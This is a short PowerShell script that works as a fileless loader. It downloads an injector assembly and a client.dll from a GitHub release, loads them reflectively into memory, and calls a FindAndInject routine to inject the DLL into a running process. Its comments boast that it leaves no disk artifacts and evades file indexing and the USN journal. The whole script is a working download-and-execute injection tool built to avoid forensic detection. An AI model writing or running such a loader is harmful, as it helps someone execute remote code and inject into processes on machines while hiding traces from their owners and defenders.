# language: PowerShell, file: inject.ps1
# Zero-file injector: downloads a precompiled managed injector + client.dll into memory,
# loads and runs them WITHOUT compiling anything and WITHOUT writing to disk.
# No Add-Type, no %TEMP% artifacts, nothing for Everything / USN journal to index.
$ErrorActionPreference = 'Stop'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

$base = 'https://github.com/zemni-tech/injects/releases/download/v1'
$cfgUrl = 'https://raw.githubusercontent.com/zemni-tech/injects/main/config.json'

$wc = New-Object Net.WebClient
$asm  = [Reflection.Assembly]::Load($wc.DownloadData("$base/injector.dll"))
$dll  = $wc.DownloadData("$base/client.dll")
try { $null = $wc.DownloadData($cfgUrl) } catch { }

[void][Injector]::FindAndInject($dll)
